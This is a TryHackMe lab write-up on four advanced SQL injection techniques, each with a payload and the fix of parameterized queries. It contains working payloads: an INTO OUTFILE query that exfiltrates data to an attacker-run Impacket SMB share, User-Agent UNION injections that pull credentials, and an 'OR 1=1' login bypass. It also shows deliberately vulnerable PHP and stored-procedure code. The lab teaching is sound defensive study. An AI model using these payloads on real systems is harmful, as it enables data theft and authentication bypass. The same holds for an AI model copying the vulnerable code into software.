---
title: "TryHackMe: Advanced SQL Injection"
description: "Four SQL injection paths beyond basic UNION extraction — out-of-band data exfiltration over SMB, HTTP header injection via User-Agent, unsafe dynamic SQL inside a stored procedure, and JSON-sourced injection — each with PoC and the one fix that closes all four."
date: 2026-12-10
categories: [TryHackMe, Web, Chaining]
tags: [sql-injection, oob, http-headers, stored-procedures, json]
severity: High
draft: false
---

<!--
  Based on the author's own lab notes from the TryHackMe Advanced SQL
  Injection room (see https://github.com/0xenamulhq/WEB1-Certification-Preparation,
  WEB1-Path/02-Injection/01.Advanced-SQL-Injection.md). Target IPs are the
  lab's own AttackBox/target addresses and carry no real-world significance.
-->

**Target:** TryHackMe Advanced SQL Injection room (MySQL + MSSQL-style exercises) · **Tools:** Impacket (`smbserver.py`), `smbclient`, cURL, Burp Suite

SQL injection doesn't stop being exploitable just because the usual signals disappear — no error message, no UNION-compatible column count in the obvious place, no form field to even inject into. This room walks four variants that each remove one of the assumptions a beginner leans on: a visible response, a form-field entry point, a hand-written query, or a plain scalar input format. We worked through all four.

## 1. Exfiltrating data out-of-band over SMB when nothing comes back in-band

The first target gave us no error output, no reflected query result, and no UNION path back through the response. So instead of reading data from the HTTP response, we made the database write its output to a file share we controlled. We started an Impacket SMB server on our AttackBox first:

```bash
cd /opt/impacket/examples
smbserver.py -smb2support -comment "My Logs Server" -debug logs /tmp
```

This maps the network share `logs` directly to our local `/tmp` directory — the share name and the local path are two different things, and it took us a moment to realize `\\10.48.93.173\logs\out.txt` actually lands at `/tmp/out.txt` on our own box, not in a folder literally named `logs`.

With the listener up, we sent the injection. The payload closes the original string, terminates the statement, and uses MySQL's `SELECT ... INTO OUTFILE` to write a second query's result to our UNC path:

```sql
1'; SELECT @@version INTO OUTFILE '\\\\10.48.93.173\\logs\\out.txt'; --
```

The SMB server logged the target connecting to us before we even checked for a file:

```text
[*] Incoming connection (10.48.131.75,50025)
[*] AUTHENTICATE_MESSAGE (\,SQLI)
[*] User SQLI\ authenticated successfully
[*] Connecting Share(2:logs)
```

A connection alone doesn't prove the write succeeded, so we confirmed it directly:

```bash
cat /tmp/out.txt
```

That gave us the MySQL version string — extracted with zero visible signal in the original HTTP response. Repeating the same technique for `@@basedir` required a second filename, since `INTO OUTFILE` refuses to overwrite an existing file:

```sql
1'; SELECT @@basedir INTO OUTFILE '\\\\10.48.93.173\\logs\\basedir.txt'; --
```

This confirmed the core idea behind OOB injection: the vulnerability never depended on the response echoing anything back. As long as the database process can reach a destination we control, we have a channel.

## 2. Jumping from the User-Agent header straight to a UNION payload

The next target logged every request's `User-Agent` header to a database table and displayed those logs back on a page. Nothing about a `User-Agent` header looks like an injectable form field, which is exactly why this one was easy to walk past — the vulnerable code lived in request-logging, not in anything a user fills in:

```php
$userAgent = $_SERVER['HTTP_USER_AGENT'];
$sql = "SELECT * FROM logs WHERE user_Agent = '$userAgent'";
```

We sent the injection as a header value with cURL, since there's no form here to submit it through:

```bash
curl -H "User-Agent: ' UNION SELECT username, password FROM user; # " \
http://10.48.131.75/httpagent/
```

Our first attempt at a different target table failed outright:

```text
The used SELECT statements have a different number of columns
```

The original query (`SELECT * FROM logs`) returns two columns — `id` and `user_Agent` — and our injected `SELECT` only returned one. Matching the column count fixed it. For the room's actual objective (the `flag` field in the `books` table), that meant selecting two columns from `books` too:

```bash
curl -H "User-Agent: ' UNION SELECT book_id, flag FROM books WHERE book_id=1; # " \
http://10.48.131.75/httpagent/
```

```text
id: 1
user_Agent: THM{HELLO}
```

This landed the flag in the second displayed field, right where `user_Agent` would normally show. The injection point and the extraction channel were both in a header no automated scanner would think to fuzz by default.

## 3. Finding the same unsafe pattern wrapped inside a stored procedure

The third exercise looked at a stored procedure — the kind of abstraction that reads, at a glance, like it should be safer than raw application-layer SQL because the logic lives inside the database itself:

```sql
CREATE PROCEDURE sp_getUserData
    @username NVARCHAR(50)
AS
BEGIN
    DECLARE @sql NVARCHAR(4000)
    SET @sql = 'SELECT * FROM users WHERE username = '''
               + @username + ''''
    EXEC(@sql)
END
```

Reading through it, the procedure does exactly what unsafe application code would do: it concatenates `@username` directly into a dynamic SQL string, then executes that string with `EXEC`. Nothing about being inside a stored procedure changes what concatenation does — a caller who controls `@username` can still restructure the query the moment it's built, before `EXEC` ever runs it.

We didn't need a live target to confirm this one; reading the procedure's source was enough to identify the exact same vulnerability pattern as Scenario 2, just moved one layer deeper into the database. The fix is also identical in kind: bind `@username` as a real parameter (via `sp_executesql`) instead of splicing it into a string that then gets executed.

## 4. Injection sourced from a parsed JSON body

The last variant took its untrusted input from a JSON request body instead of a header, a form field, or a stored-procedure parameter:

```json
{
  "username": "admin' OR '1'='1--",
  "password": "password"
}
```

Once the application extracted `username` from the parsed JSON object, it landed in a query exactly the same way a URL parameter would:

```sql
SELECT * FROM users
WHERE username = 'admin' OR '1'='1--'
AND password = 'password';
```

Parsing JSON safely into a native string doesn't sanitize that string for SQL — the parser's responsibility ends at producing a value, and whatever the application does with that value afterward is what decides the outcome. This condition, if reached, would bypass the password check entirely by making the `WHERE` clause evaluate to true regardless of the supplied password.

## Conclusion

1. OOB extraction over SMB pulled data out of an endpoint with zero in-band signal, using `SELECT ... INTO OUTFILE` and an Impacket listener as the exfiltration channel.
2. UNION-based injection through the `User-Agent` header retrieved the room's flag from an unrelated table, once the injected `SELECT`'s column count matched the original query.
3. A stored procedure using string-concatenated dynamic SQL inside `EXEC()` carried the identical vulnerability as unsafe application code, just one layer deeper.
4. A JSON-sourced field reached the same unparameterized query path as any other input, because parsing JSON safely says nothing about what happens to the values afterward.

All four scenarios reduce to the same root cause: untrusted data crossing from the data part of a query into the code part. The input's source (URL, header, stored-procedure parameter, JSON field) and the extraction channel (in-band, out-of-band) change how the bug is found and exploited, but not whether it exists. Parameterized queries — real parameter binding, not string concatenation wrapped in a procedure or fed through a parser — are the one fix that closes every variant at once.

## References

- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89: Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html)
- The private study workspace's SQL Injection page, which covers these same four scenarios alongside the full in-band/blind/OOB mental model and a source-to-sink whitebox walkthrough.
